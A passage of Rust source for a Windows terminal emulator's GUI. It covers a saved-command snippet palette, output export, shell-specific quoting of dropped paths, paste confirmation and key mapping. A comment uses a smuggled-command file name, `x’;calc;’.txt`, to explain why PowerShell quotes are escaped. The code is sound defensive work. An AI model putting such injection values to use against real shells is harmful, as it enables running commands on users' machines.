                make_default = builtins.first().map(|b| b.key.clone());
            }
            if let Some(e) = self.prof_ed.as_mut() {
                e.form = None;
            }
        }
        if let Some(i) = delete {
            let gone = {
                let mut l = custom_cell().lock().unwrap();
                (i < l.len()).then(|| l.remove(i).key)
            };
            self.persist(Changed::Custom);
            if gone.is_some_and(|k| k == self.default_profile) {
                make_default = builtins.first().map(|b| b.key.clone());
            }
            if let Some(e) = self.prof_ed.as_mut() {
                e.confirm_del = None;
            }
        }
        if let Some(k) = make_default {
            self.default_profile = k;
            self.persist(Changed::Profile);
        }
        if let Some(k) = open {
            let cwd = self.tabs.get(self.active).map(|t| t.cur_dir()).unwrap_or_else(Self::home);
            if self.new_tab(ctx, &k, cwd) {
                close = true;
            }
        }
        if close {
            self.prof_ed = None;
            self.want_focus = true;
        }
    }

    fn toggle_snips(&mut self) {
        if self.snips.take().is_none() {
            self.snips = Some(SnipPalette { focus: true, ..Default::default() });
        } else {
            self.want_focus = true;
        }
    }

    /// The snippet palette: filter, pick with ↑ / ↓ and Enter (or a click), add / edit / delete.
    /// A snippet is typed at the active tab's prompt as one line and never run.
    fn snips_ui(&mut self, ctx: &egui::Context, p: &Palette) {
        let Some(sp) = self.snips.as_mut() else { return };
        let list = snippets_cell().lock().unwrap().clone();
        let shown = filter_snippets(&list, &sp.query);
        sp.cur = sp.cur.min(shown.len().saturating_sub(1));
        let has_tab = !self.tabs.is_empty();
        let (mut paste, mut close, mut save, mut delete) = (None::<usize>, false, None::<(Option<usize>, Snippet)>, None::<usize>);
        let r = egui::Modal::new(egui::Id::NULL.with("term-snippets")).frame(egui::Frame::new().fill(p.bg).stroke(egui::Stroke::new(1.0, p.border)).corner_radius(10).inner_margin(16)).show(ctx, |ui| {
            ui.set_width(dialog_width(540.0, ctx.content_rect().width()));
            ui.horizontal(|ui| {
                crate::icons::show(ui, "snippet", 16.0, p.accent);
                let title = match &sp.form {
                    None => crate::i18n::t("Đoạn lệnh đã lưu"),
                    Some((None, _)) => crate::i18n::t("Thêm đoạn lệnh"),
                    Some(_) => crate::i18n::t("Sửa đoạn lệnh"),
                };
                ui.label(RichText::new(title).family(crate::theme::semibold()).size(16.0).color(p.fg));
            });
            ui.label(RichText::new(crate::i18n::t("Dán vào dấu nhắc của tab đang mở dưới dạng một dòng — không tự nhấn Enter, bạn xem lại rồi tự chạy.")).size(12.0).color(p.fg3));
            ui.add_space(8.0);
            if let Some((idx, s)) = sp.form.as_mut() {
                // Add / edit.
                let fw = fields_width(ui, dialog_width(540.0, ctx.content_rect().width()), &["Tên", "Lệnh"]);
                egui::Grid::new("term-snip-form").num_columns(2).spacing([10.0, 8.0]).show(ui, |ui| {
                    ui.label(crate::i18n::t("Tên"));
                    let nr = ui.add(egui::TextEdit::singleline(&mut s.name).hint_text(crate::i18n::t("vd. Dọn build")).desired_width(fw).min_size(egui::vec2(0.0, 30.0)).align(egui::Align2::LEFT_CENTER));
                    if std::mem::take(&mut sp.focus) {
                        nr.request_focus();
                    }
                    ui.end_row();
                    ui.label(crate::i18n::t("Lệnh"));
                    ui.add(egui::TextEdit::singleline(&mut s.text).font(egui::TextStyle::Monospace).hint_text("cargo clean && cargo build").desired_width(fw).min_size(egui::vec2(0.0, 30.0)).align(egui::Align2::LEFT_CENTER));
                    ui.end_row();
                });
                ui.add_space(10.0);
                let ok = !snippet_paste_text(&s.text).is_empty();
                ui.horizontal(|ui| {
                    if ui.add_enabled(ok, crate::kit::primary(crate::i18n::t("Lưu"), p).min_size(egui::vec2(0.0, 30.0))).clicked() || (ok && ui.input(|i| i.key_pressed(egui::Key::Enter))) {
                        save = Some((*idx, s.clone()));
                    }
                    if crate::kit::btn(ui, p, "", crate::i18n::t("Huỷ")).clicked() || ui.input(|i| i.key_pressed(egui::Key::Escape)) {
                        save = Some((Some(usize::MAX), Snippet::default()));
                    }
                });
                return;
            }
            let qr = ui.add(egui::TextEdit::singleline(&mut sp.query).hint_text(crate::i18n::t("Lọc theo tên hoặc lệnh…")).desired_width(f32::INFINITY).min_size(egui::vec2(0.0, 30.0)).align(egui::Align2::LEFT_CENTER));
            if std::mem::take(&mut sp.focus) {
                qr.request_focus();
            }
            if qr.changed() {
                sp.cur = 0;
                sp.confirm_del = None;
            }
            let (up, down, enter) = ui.input_mut(|i| (i.consume_key(egui::Modifiers::NONE, egui::Key::ArrowUp), i.consume_key(egui::Modifiers::NONE, egui::Key::ArrowDown), i.key_pressed(egui::Key::Enter)));
            if up {
                sp.cur = sp.cur.saturating_sub(1);
            }
            if down && sp.cur + 1 < shown.len() {
                sp.cur += 1;
            }
            if enter && sp.confirm_del.is_none() && has_tab {
                paste = shown.get(sp.cur).copied();
            }
            ui.add_space(6.0);
            if list.is_empty() {
                ui.add_space(14.0);
                ui.vertical_centered(|ui| {
                    crate::icons::show(ui, "snippet", 28.0, p.fg3);
                    ui.label(RichText::new(crate::i18n::t("Chưa có đoạn lệnh nào")).family(crate::theme::semibold()).color(p.fg));
                    ui.label(RichText::new(crate::i18n::t("Lưu các lệnh hay dùng để dán nhanh vào terminal.")).size(12.0).color(p.fg3));
                });
                ui.add_space(14.0);
            } else if shown.is_empty() {
                ui.add_space(10.0);
                ui.vertical_centered(|ui| ui.label(RichText::new(crate::i18n::t("Không có đoạn lệnh khớp")).color(p.fg3)));
                ui.add_space(10.0);
            }
            egui::ScrollArea::vertical().max_height(330.0).auto_shrink([false, true]).show(ui, |ui| {
                for (row, &i) in shown.iter().enumerate() {
                    let s = &list[i];
                    if sp.confirm_del == Some(i) {
                        ui.horizontal(|ui| {
                            ui.set_min_height(34.0);
                            ui.label(RichText::new(crate::i18n::tf(format!("Xoá đoạn lệnh «{}»?", s.name))).color(p.fg));
                            ui.with_layout(egui::Layout::right_to_left(egui::Align::Center), |ui| {
                                if crate::kit::btn(ui, p, "", crate::i18n::t("Huỷ")).clicked() {
                                    sp.confirm_del = None;
                                }
                                if crate::kit::danger_btn(ui, p, "trash", crate::i18n::t("Xoá")).clicked() {
                                    delete = Some(i);
                                }
                            });
                        });
                        continue;
                    }
                    let (rect, resp) = ui.allocate_exact_size(egui::vec2(ui.available_width(), 40.0), egui::Sense::click());
                    let on = row == sp.cur;
                    if on {
                        ui.painter().rect_filled(rect, 6.0, p.sel);
                    } else if resp.hovered() {
                        ui.painter().rect_filled(rect, 6.0, p.bg3);
                    }
                    let tw = rect.width() - 80.0;
                    let name = crate::kit::elide(ui, &s.name, tw, 13.5);
                    ui.painter().text(egui::pos2(rect.left() + 10.0, rect.top() + 11.0), egui::Align2::LEFT_CENTER, name, egui::FontId::new(13.0, crate::theme::semibold()), p.fg);
                    let mono = egui::FontId::monospace(11.5);
                    let cmd = crate::kit::elide_with(&snippet_paste_text(&s.text), tw, |x| ui.fonts_mut(|g| g.layout_no_wrap(x.to_string(), mono.clone(), p.fg).size().x));
                    ui.painter().text(egui::pos2(rect.left() + 10.0, rect.top() + 28.0), egui::Align2::LEFT_CENTER, cmd, egui::FontId::monospace(11.5), p.fg2);
                    // Edit / delete, at the right of the row.
                    let mut child = ui.new_child(egui::UiBuilder::new().max_rect(egui::Rect::from_min_max(egui::pos2(rect.right() - 68.0, rect.top() + 5.0), rect.max - egui::vec2(4.0, 5.0))).layout(egui::Layout::right_to_left(egui::Align::Center)));
                    let mut on_btn = false;
                    if resp.hovered() || on || child.rect_contains_pointer(child.max_rect()) {
                        let d = crate::kit::icon_btn(&mut child, p, "trash", crate::i18n::t("Xoá"));
                        on_btn |= d.hovered();
                        if d.clicked() {
                            sp.confirm_del = Some(i);
                        }
                        let e = crate::kit::icon_btn(&mut child, p, "edit", crate::i18n::t("Sửa"));
                        on_btn |= e.hovered();
                        if e.clicked() {
                            sp.form = Some((Some(i), s.clone()));
                            sp.focus = true;
                        }
                    }
                    let resp = resp.on_hover_text(if has_tab { crate::i18n::t("Bấm để dán vào dấu nhắc (không chạy)") } else { crate::i18n::t("Chưa có tab nào để dán") });
                    if resp.clicked() && !on_btn && has_tab {
                        paste = Some(i);
                    }
                    if on && (up || down) {
                        resp.scroll_to_me(None);
                    }
                }
            });
            ui.add_space(8.0);
            ui.horizontal(|ui| {
                if crate::kit::btn(ui, p, "plus", crate::i18n::t("Thêm đoạn lệnh")).clicked() {
                    // Start from the query when it looks like a command.
                    let text = if shown.is_empty() { sp.query.trim().to_string() } else { String::new() };
                    sp.form = Some((None, Snippet { name: String::new(), text }));
                    sp.focus = true;
                }
                ui.with_layout(egui::Layout::right_to_left(egui::Align::Center), |ui| {
                    if crate::kit::btn(ui, p, "", crate::i18n::t("Đóng")).clicked() {
                        close = true;
                    }
                    ui.label(RichText::new(crate::i18n::t("↑ / ↓ chọn · Enter dán · Esc đóng")).size(11.5).color(p.fg3));
                });
            });
        });
        let in_form = self.snips.as_ref().is_some_and(|s| s.form.is_some());
        if r.should_close() && !in_form {
            close = true;
        }
        if let Some((idx, mut s)) = save {
            let sp = self.snips.as_mut().unwrap();
            sp.form = None;
            sp.focus = true;
            if idx != Some(usize::MAX) {
                s.text = snippet_paste_text(&s.text);
                s.name = s.name.trim().to_string();
                if s.name.is_empty() {
                    s.name = s.text.chars().take(40).collect();
                }
                {
                    let mut l = snippets_cell().lock().unwrap();
                    match idx {
                        Some(i) if i < l.len() => l[i] = s,
                        _ => l.push(s),
                    }
                }
                self.persist(Changed::Snippets);
            }
        }
        if let Some(i) = delete {
            {
                let mut l = snippets_cell().lock().unwrap();
                if i < l.len() {
                    l.remove(i);
                }
            }
            self.persist(Changed::Snippets);
            if let Some(sp) = self.snips.as_mut() {
                sp.confirm_del = None;
            }
        }
        if let (Some(i), Some(t)) = (paste, self.tabs.get_mut(self.active)) {
            if let Some(s) = list.get(i) {
                scroll_to_bottom(t);
                t.paste(&snippet_paste_text(&s.text));
                crate::kit::toast(ctx, crate::kit::Kind::Ok, crate::i18n::t("Đã dán lệnh — nhấn Enter để chạy"));
            }
            close = true;
        }
        if close {
            self.snips = None;
            self.want_focus = true;
        }
    }
}

/// "Save output to file": the whole scrollback and screen of `t` to a file the user picks.
fn export_tab(ctx: &egui::Context, t: &Session) {
    let text = {
        let mut g = t.parser.lock().unwrap();
        export_text(&all_lines(&mut g))
    };
    let stamp = chrono::Local::now().format("%Y%m%d-%H%M%S").to_string();
    let start = t.shown_dir();
    let Some(path) = rfd::FileDialog::new().set_directory(start).set_file_name(export_file_name(&t.title(), &stamp)).add_filter("Text", &["txt", "log"]).save_file() else { return };
    match std::fs::write(&path, text) {
        Ok(()) => crate::kit::toast(ctx, crate::kit::Kind::Ok, crate::i18n::tf(format!("Đã lưu output vào {}", path.display()))),
        Err(e) => crate::kit::toast(ctx, crate::kit::Kind::Error, crate::i18n::tf(format!("Không lưu được file: {e}"))),
    }
}

/// A brand colour lifted to a readable brightness for the dark theme (Codex's green and
/// Copilot's purple are dim on a dark panel); bright ones are left alone.
fn on_dark(c: Color32) -> Color32 {
    let lum = (0.299 * c.r() as f32 + 0.587 * c.g() as f32 + 0.114 * c.b() as f32) / 255.0;
    crate::kit::mix(c, Color32::WHITE, ((0.62 - lum) / (1.0 - lum)).clamp(0.0, 1.0))
}

/// A path field with a "Choose…" button, `w` px together like the fields above it. True when the
/// button was pressed.
fn pick_row(ui: &mut egui::Ui, p: &Palette, w: f32, text: &mut String, hint: &str, mono: bool) -> bool {
    ui.allocate_ui_with_layout(egui::vec2(w, 30.0), egui::Layout::right_to_left(egui::Align::Center), |ui| {
        // The button first (from the right): the field takes what its label leaves.
        let picked = crate::kit::btn(ui, p, "", crate::i18n::t("Chọn…")).clicked();
        let mut e = egui::TextEdit::singleline(text).hint_text(hint).desired_width(ui.available_width()).min_size(egui::vec2(0.0, 30.0)).align(egui::Align2::LEFT_CENTER);
        if mono {
            e = e.font(egui::TextStyle::Monospace);
        }
        ui.add(e);
        picked
    })
    .inner
}

/// An icon-only chip for the right of the tab strip: the outline and height of the agent chips.
/// It looks pressed while its own menu is open.
fn chip_btn(ui: &mut egui::Ui, p: &Palette, icon: &str, tip: &str) -> egui::Response {
    chip_btn_on(ui, p, icon, tip, false)
}

/// `on`: pressed, for a menu whose open state is not egui's.
fn chip_btn_on(ui: &mut egui::Ui, p: &Palette, icon: &str, tip: &str, on: bool) -> egui::Response {
    let (rect, resp) = ui.allocate_exact_size(egui::vec2(30.0, 30.0), egui::Sense::click());
    let (h, d) = crate::kit::anim(ui, &resp);
    let open = on || egui::Popup::is_id_open(ui.ctx(), egui::Popup::default_response_id(&resp));
    let r = rect.shrink2(egui::vec2(1.0, 1.0)).translate(egui::vec2(0.0, d));
    let (fill, stroke, fg) = if open {
        (crate::kit::mix(p.panel, p.accent, 0.2), crate::kit::mix(p.border, p.accent, 0.7), p.fg)
    } else {
        (crate::kit::mix(p.panel, p.accent, 0.10 * h + 0.04 * d), crate::kit::mix(p.border, p.accent, 0.55 * h), crate::kit::mix(p.fg2, p.fg, h))
    };
    ui.painter().rect(r, 7.0, fill, egui::Stroke::new(1.0, stroke), egui::StrokeKind::Inside);
    crate::icons::paint(ui, egui::Rect::from_center_size(r.center(), egui::vec2(15.0, 15.0)), icon, 15.0, fg);
    if tip.is_empty() { resp } else { resp.on_hover_text(tip) }
}

/// A small pill button with a coloured dot, for the agent quick-launch row.
fn agent_btn(ui: &mut egui::Ui, p: &Palette, label: &str, dot: Color32) -> egui::Response {
    let dot = if p.dark { on_dark(dot) } else { dot };
    let font = egui::FontId::new(12.0, crate::theme::semibold());
    let tw = ui.fonts_mut(|f| f.layout_no_wrap(label.to_string(), font.clone(), p.fg).size().x);
    let (rect, resp) = ui.allocate_exact_size(egui::vec2(tw + 34.0, 30.0), egui::Sense::click());
    let (h, d) = crate::kit::anim(ui, &resp);
    let r = rect.shrink2(egui::vec2(1.0, 1.0)).translate(egui::vec2(0.0, d));
    let fill = crate::kit::mix(p.panel, dot, 0.10 * h + 0.04 * d);
    let stroke = crate::kit::mix(p.border, dot, 0.55 * h);
    ui.painter().rect(r, 7.0, fill, egui::Stroke::new(1.0, stroke), egui::StrokeKind::Inside);
    let icon = agent_icon(label);
    crate::icons::paint(ui, egui::Rect::from_center_size(egui::pos2(r.left() + 14.0, r.center().y), egui::vec2(14.0 + h, 14.0 + h)), icon, 15.0, dot);
    ui.painter().text(egui::pos2(r.left() + 25.0, r.center().y), egui::Align2::LEFT_CENTER, label, font, crate::kit::mix(p.fg2, p.fg, h));
    resp
}

/// Dropped paths: the folders (to open a tab in) and the files (to type the path of). Network
/// paths are left out (looking at them would reach out to the host).
fn split_drops(paths: &[PathBuf]) -> (Vec<PathBuf>, Vec<PathBuf>) {
    let local: Vec<&PathBuf> = paths.iter().filter(|p| !p.as_os_str().is_empty() && !is_remote(&p.to_string_lossy())).collect();
    let dirs = local.iter().filter(|p| p.is_dir()).map(|p| p.to_path_buf()).collect();
    let files = local.iter().filter(|p| !p.is_dir()).map(|p| p.to_path_buf()).collect();
    (dirs, files)
}

/// The inside of a PowerShell single-quoted string. PowerShell ends such a string at any of
/// U+0027, U+2018, U+2019, U+201A and U+201B, so each one is doubled: a dropped file named
/// `x’;calc;’.txt` must stay a name and not become a command.
pub(crate) fn ps_single(s: &str) -> String {
    let mut out = String::with_capacity(s.len() + 2);
    for c in s.chars() {
        if matches!(c, '\'' | '\u{2018}' | '\u{2019}' | '\u{201a}' | '\u{201b}') {
            out.push(c);
        }
        out.push(c);
    }
    out
}

/// How [`quote_path`] writes for a tab's shell: its id, or for a user's own profile the shell its
/// program is. A shell nothing is known of stays "custom".
fn drop_kind(p: &Profile) -> &'static str {
    if p.id != "custom" {
        return p.id;
    }
    let exe = p.exe.trim().trim_matches('"').replace('/', "\\").to_ascii_lowercase();
    let name = exe.rsplit('\\').next().unwrap_or("");
    match name.trim_end_matches(".exe") {
        "wsl" => "wsl",
        // Windows' own bash.exe starts WSL.
        "bash" if ["\\system32\\", "\\sysnative\\", "\\windowsapps\\"].iter().any(|d| exe.contains(d)) => "wsl",
        "bash" | "sh" | "zsh" | "dash" | "ksh" | "fish" | "git-bash" => "gitbash",
        _ => "custom",
    }
}

/// Whether a path must not be typed at a prompt of `kind`: an unknown shell may run what stands in
/// `$(…)` or backticks inside the double quotes.
fn unsafe_to_type(path: &Path, kind: &str) -> bool {
    kind == "custom" && path.to_string_lossy().contains(['$', '`'])
}

/// A path as typed at a prompt of shell `kind`: quoted only when it has to be, the way that
/// shell reads quotes, as a Linux path in WSL.
fn quote_path(path: &Path, kind: &str) -> String {
    let raw = path.to_string_lossy().into_owned();
    let plain = |s: &str, extra: &str| !s.is_empty() && s.chars().all(|c| c.is_alphanumeric() || "_-.:\\/".contains(c) || extra.contains(c));
    let sh = |s: String| if plain(&s, "") && !s.contains('\\') { s } else { format!("'{}'", s.replace('\'', "'\\''")) };
    match kind {
        "pwsh" | "powershell" | "agent" => {
            if plain(&raw, "") { raw } else { format!("'{}'", ps_single(&raw)) }
        }
        "wsl" => sh(win_to_wsl(&raw).unwrap_or(raw)),
        "gitbash" => sh(raw.replace('\\', "/")),
        // The shell at the other end; its path is this machine's, but must stay a name there.
        "ssh" => sh(raw),
        _ => {
            if plain(&raw, "'") { raw } else { format!("\"{raw}\"") }
        }
    }
}

/// Whether a paste is held for a yes: it has a line break (each line may run as a command, a
/// trailing one runs the last) and no full-screen program (an editor) is taking it.
fn paste_needs_confirm(text: &str, alt_screen: bool) -> bool {
    !alt_screen && text.contains(['\r', '\n', '\u{85}', '\u{2028}', '\u{2029}'])
}

/// The lines of a paste as the confirmation shows them, and whether it ends with a line break.
fn paste_preview(text: &str) -> (Vec<String>, bool) {
    let norm = text.replace("\r\n", "\n").replace(['\r', '\u{85}', '\u{2028}', '\u{2029}'], "\n");
    let ends = norm.ends_with('\n');
    (norm.lines().map(|l| l.replace('\t', "    ")).collect(), ends)
}

/// What a Cut event sends. egui makes one of Ctrl+X and of Shift+Delete alike: Shift+Delete must
/// stay a Delete key (as Ctrl+X it quits nano or starts a bash C-x chord).
fn cut_bytes(shift: bool, ctrl: bool) -> &'static [u8] {
    if shift && !ctrl { b"\x1b[3;2~" } else { b"\x18" }
}

/// What text `s` sends while Alt is in play. egui gives Alt+B as a key and then as the text "b":
/// `after_alt` (that key came just before) makes it ESC b, once, whatever the key (Alt+. too).
/// Text with Alt held and no such key belongs to a shortcut the app used (Alt+Shift+D): None.
fn alt_text(s: String, after_alt: bool, alt_held: bool) -> Option<String> {
    match (after_alt, alt_held) {
        (true, _) => Some(format!("\x1b{s}")),
        (false, true) => None,
        (false, false) => Some(s),
    }
}

/// What Enter sends. Alt+Enter is ESC CR. Shift+Enter starts a new line without running: in
/// PSReadLine as the console's own key record (ConPTY reads ESC [ Vk;Sc;Uc;Kd;Cs;Rc _), Ctrl+Enter
/// likewise; the AI agents take ESC CR for it. Elsewhere it is a plain Enter.
fn enter_seq(shift: bool, alt: bool, ctrl: bool, profile_id: &str) -> &'static str {
    let ps = matches!(profile_id, "pwsh" | "powershell");
    match (alt, shift, ctrl) {
        (true, _, _) => "\x1b\r",
        (_, true, false) if profile_id == "agent" => "\x1b\r",
        (_, true, false) if ps => "\x1b[13;28;13;1;16;1_",
        (_, false, true) if ps => "\x1b[13;28;10;1;8;1_",
        _ => "\r",
    }
}

/// enter_seq for this console host: without win32-input-mode a key record is a plain Enter.
fn enter_for_host(seq: &'static str, win32_input: bool) -> &'static str {
    if !win32_input && seq.ends_with('_') { "\r" } else { seq }
}

/// Sends keyboard input to the shell; returns what was sent (for broadcast input) and a paste
/// held back for a yes (`warn`: multi-line pastes are asked about).
fn keyboard(ui: &egui::Ui, t: &mut Session, ctx: &egui::Context, warn: bool) -> (Vec<Sent>, Option<String>) {
    let mut out = vec![];
    let mut held = None;
    let events = ui.input(|i| i.events.clone());
    let (app, alt, win32) = {
        let g = t.parser.lock().unwrap();
        (g.screen().application_cursor(), g.screen().alternate_screen(), g.callbacks().win32_input)
    };
    let alt_held = ui.input(|i| i.modifiers.alt);
    // The event before was Alt and a key: the text that follows is that key's.
    let mut alt_key = false;
    for e in events {
        let after_alt = std::mem::take(&mut alt_key);
        match e {
            egui::Event::Text(s) => {
                let Some(s) = alt_text(s, after_alt, alt_held) else { continue };
                t.sel = None;
                scroll_to_bottom(t);
                t.send(s.as_bytes());
                out.push(Sent::Bytes(s.into_bytes()));
            }
            egui::Event::Paste(s) if warn && paste_needs_confirm(&s, alt) => held = Some(s),
            egui::Event::Paste(s) => {
                scroll_to_bottom(t);
                t.paste(&s);
                out.push(Sent::Paste(s));
            }
            egui::Event::Copy => match t.selected_text() {
                Some(s) => {
                    ctx.copy_text(s);
                    t.sel = None;
                }
                None => {
                    t.send(b"\x03");
                    out.push(Sent::Bytes(b"\x03".to_vec()));
                }
            },
            egui::Event::Cut => {
                let m = ui.input(|i| i.modifiers);
                // Ctrl+X never comes with Shift: Ctrl+Shift+Delete is a Delete too.
                let b = cut_bytes(m.shift, m.ctrl && !m.shift);
                t.sel = None;
                scroll_to_bottom(t);
                t.send(b);
                out.push(Sent::Bytes(b.to_vec()));
            }
            egui::Event::Key { key, pressed: true, modifiers: m, .. } => {
                use egui::Key as K;
                alt_key = m.alt && !m.ctrl;
                // Ctrl+Shift+C / V: always copy / paste.
                if m.ctrl && m.shift && key == K::C {
                    if let Some(s) = t.selected_text() {
                        ctx.copy_text(s);
                    }
                    continue;
                }
                // Ctrl+Shift+A: select everything, the scrollback too.
                if m.ctrl && m.shift && key == K::A {
                    select_all(t);
                    continue;
                }
                if m.ctrl && m.shift && key == K::V {
                    ctx.send_viewport_cmd(egui::ViewportCommand::RequestPaste);
                    continue;
                }
                // Ctrl+Shift+Home / End: the top of the scrollback / back to the end.
                if m.ctrl && m.shift && matches!(key, K::Home | K::End) {
                    let mut p = t.parser.lock().unwrap();
                    p.screen_mut().set_scrollback(if key == K::Home { usize::MAX } else { 0 });
                    continue;
                }
                if m.shift && matches!(key, K::PageUp | K::PageDown) {
                    let mut p = t.parser.lock().unwrap();
                    let page = p.screen().size().0.get() as i32 - 1;
                    let cur = p.screen().scrollback() as i32;
                    p.screen_mut().set_scrollback((cur + if key == K::PageUp { page } else { -page }).max(0) as usize);
                    continue;
                }
                let arrow = |c: char| if app { format!("\x1bO{c}") } else { format!("\x1b[{c}") };
                let modded = |c: char| {
                    let n = 1 + u8::from(m.shift) + 2 * u8::from(m.alt) + 4 * u8::from(m.ctrl);
                    if n > 1 { Some(format!("\x1b[1;{n}{c}")) } else { None }
                };
                // Delete, Page Up, F5…: with Ctrl, Alt or Shift too (Ctrl+Delete deletes a word).
                let tilde = |k: u8| {
                    let n = 1 + u8::from(m.shift) + 2 * u8::from(m.alt) + 4 * u8::from(m.ctrl);
                    if n > 1 { format!("\x1b[{k};{n}~") } else { format!("\x1b[{k}~") }
                };
                let seq: Option<String> = match key {
                    K::Enter => Some(enter_for_host(enter_seq(m.shift, m.alt, m.ctrl, t.profile.id), win32).into()),
                    K::Tab => Some(if m.shift { "\x1b[Z".into() } else { "\t".into() }),
                    K::Backspace => Some(if m.ctrl { "\x08".into() } else if m.alt { "\x1b\x7f".into() } else { "\x7f".into() }),
                    K::Escape => Some("\x1b".into()),
                    K::ArrowUp => Some(modded('A').unwrap_or_else(|| arrow('A'))),
                    K::ArrowDown => Some(modded('B').unwrap_or_else(|| arrow('B'))),
                    K::ArrowRight => Some(modded('C').unwrap_or_else(|| arrow('C'))),
                    K::ArrowLeft => Some(modded('D').unwrap_or_else(|| arrow('D'))),
                    K::Home => Some(modded('H').unwrap_or_else(|| arrow('H'))),
                    K::End => Some(modded('F').unwrap_or_else(|| arrow('F'))),
                    K::PageUp => Some(tilde(5)),
                    K::PageDown => Some(tilde(6)),
                    K::Insert => Some(tilde(2)),
                    K::Delete => Some(tilde(3)),
                    K::F1 => Some(modded('P').unwrap_or_else(|| "\x1bOP".into())),
                    K::F2 => Some(modded('Q').unwrap_or_else(|| "\x1bOQ".into())),
                    K::F3 => Some(modded('R').unwrap_or_else(|| "\x1bOR".into())),
                    K::F4 => Some(modded('S').unwrap_or_else(|| "\x1bOS".into())),
                    K::F5 => Some(tilde(15)),
                    K::F6 => Some(tilde(17)),
                    K::F7 => Some(tilde(18)),
                    K::F8 => Some(tilde(19)),
                    K::F9 => Some(tilde(20)),
                    K::F10 => Some(tilde(21)),
                    K::F11 => Some(tilde(23)),
                    K::F12 => Some(tilde(24)),
                    // Ctrl+letter; C, V and X arrive as Copy / Paste / Cut events instead.
                    k if m.ctrl && !m.shift && !matches!(k, K::C | K::V | K::X) => {
                        let name = k.name();
                        let ch = name.chars().next().filter(|_| name.len() == 1);
                        match ch {
                            Some(c) if c.is_ascii_alphabetic() => Some(((c.to_ascii_uppercase() as u8 - b'A' + 1) as char).to_string()),
                            _ if k == K::Space => Some("\0".into()),
                            _ if k == K::OpenBracket => Some("\x1b".into()),
                            _ if k == K::Backslash => Some("\x1c".into()),
                            _ if k == K::CloseBracket => Some("\x1d".into()),
                            // Undo in readline and PSReadLine.
                            _ if k == K::Slash => Some("\x1f".into()),
                            _ => None,
                        }
                    }
                    // Alt+letter comes as the Text event after this one (see alt_text).
                    _ => None,
                };
                if let Some(s) = seq {
                    t.sel = None;
                    scroll_to_bottom(t);
                    if s == "\r" {
                        enter_mark(t);
                    }
                    t.send(s.as_bytes());
                    out.push(Sent::Bytes(s.into_bytes()));
                }
            }
            _ => {}
        }
    }
    (out, held)
}

/// A link found in the terminal text.
#[derive(Debug, PartialEq)]
enum Link {
    Url(String),
    /// An existing file, with the 1-based line and column after it (path:12:5), 0 if none.
    File(PathBuf, usize, usize),
}

/// The place in brackets that starts at `open`: "(12)", "(12,5)" or a range "(12,5,12,9)", "(12-14)"
/// as C#, MSBuild and tsc print it: (column after it, line, column or 0).
fn paren_place(chars: &[char], open: usize) -> Option<(usize, usize, usize)> {
    if chars.get(open) != Some(&'(') {
        return None;
    }
    let len = chars[open + 1..].iter().take(40).position(|c| *c == ')')?;
    let end = open + len + 2;
    // "copy(1).txt" is a name, not a place.
    if chars.get(end).is_some_and(|c| c.is_alphanumeric() || "_/\\([".contains(*c)) || (chars.get(end) == Some(&'.') && chars.get(end + 1).is_some_and(|c| c.is_alphanumeric())) {
        return None;
    }
    let inner: String = chars[open + 1..end - 1].iter().collect();
    let mut nums = vec![];
    for part in inner.split(',') {
        let mut ends = part.trim().split('-');
        let first = ends.next().unwrap_or_default();
        if !first.chars().all(|c| c.is_ascii_digit()) || !ends.all(|n| !n.is_empty() && n.chars().all(|c| c.is_ascii_digit())) {
            return None;
        }
        nums.push(first.parse::<usize>().ok()?);
    }
    (nums.len() <= 4).then(|| (end, nums[0], nums.get(1).copied().unwrap_or(0)))
}

/// The line in Python's `File "path", line 12`, read from the closing quote at `quote` on.
fn quoted_line(chars: &[char], quote: usize) -> Option<usize> {
    let rest: String = chars.get(quote..)?.iter().take(28).collect();
    let digits: String = rest.strip_prefix("\", line ")?.chars().take_while(char::is_ascii_digit).collect();
    digits.parse().ok()
}

/// The link under column `col` of `line`: (first column, end column, link). Paths are
/// resolved against `cwd` and must exist. In a WSL session (`wsl` is the distro) an absolute
/// path is a Linux one. The place after a path may be :12:5, (12,5) or, as Python prints it,
/// `"path", line 12`.
fn link_at(line: &str, col: usize, cwd: &Path, wsl: Option<&str>) -> Option<(usize, usize, Link)> {
    let chars: Vec<char> = line.chars().collect();
    if col >= chars.len() || chars[col].is_whitespace() {
        return None;
    }
    let stop = |c: char| c.is_whitespace() || "\"'<>()[]{}|`".contains(c);
    // On the place after a path, "(12,5)": the link is the path before it.
    let open = (col.saturating_sub(40)..=col).rev().find(|&i| chars[i] == '(');
    let open = open.filter(|&i| i > 0 && !stop(chars[i - 1]) && paren_place(&chars, i).is_some_and(|x| col < x.0));
    let mut a = open.map_or(col, |i| i - 1);
    while a > 0 && !stop(chars[a - 1]) {
        a -= 1;
    }
    let mut b = open.unwrap_or(col + 1);
    while b < chars.len() && !stop(chars[b]) {
        b += 1;
    }
    let word_end = b;
    let mut word: String = chars[a..b].iter().collect();
    // Trailing punctuation is not part of the link.
    while word.ends_with(['.', ',', ';', '!', '?']) || (word.ends_with(':') && !word.ends_with(":/")) {
        word.pop();
        b -= 1;
    }
    if word.starts_with("http://") || word.starts_with("https://") {
        return (col < b).then_some((a, b, Link::Url(word)));
    }
    // path, path:line, path:line:col, path(line,col)
    let mut parts: Vec<&str> = word.rsplitn(3, ':').collect();
    parts.reverse();
    let mut nums = vec![];
    while parts.len() > 1 && parts.last().is_some_and(|x| !x.is_empty() && x.chars().all(|c| c.is_ascii_digit())) {
        nums.insert(0, parts.pop().unwrap().parse::<usize>().unwrap_or(0));
    }
    // The place after the word, when the word has none and runs right up to it.
    if nums.is_empty() && b == word_end {
        if let Some((end, line, column)) = paren_place(&chars, b) {
            nums = vec![line, column];
            b = end;
        } else if let Some(line) = quoted_line(&chars, b) {
            nums = vec![line];
        }
    }
    if col >= b {
        return None;
    }
    let path_text = parts.join(":");
    if path_text.len() < 2 || !(path_text.contains(['/', '\\', '.'])) {
        return None;
    }
    let raw = PathBuf::from(path_text.replace('/', std::path::MAIN_SEPARATOR_STR));
    let linux = wsl.filter(|_| path_text.starts_with('/')).and_then(|distro| wsl_to_win(distro, &path_text));
    let full = match linux {
        Some(p) => p,
        None if raw.is_absolute() => raw,
        None => cwd.join(raw),
    };
    if is_remote(&full.to_string_lossy()) {
        return None;
    }
    if !full.is_file() {
        return None;
    }
    Some((a, b, Link::File(full, nums.first().copied().unwrap_or(0), nums.get(1).copied().unwrap_or(0))))
}

/// Whether "Run again" presses Enter: only for text the shell's hook sent in a C mark, and
/// never in cmd, whose marks any program it runs can forge.
fn rerun_runs(profile_id: &str, trusted: bool) -> bool {
    trusted && profile_id != "cmd"
}

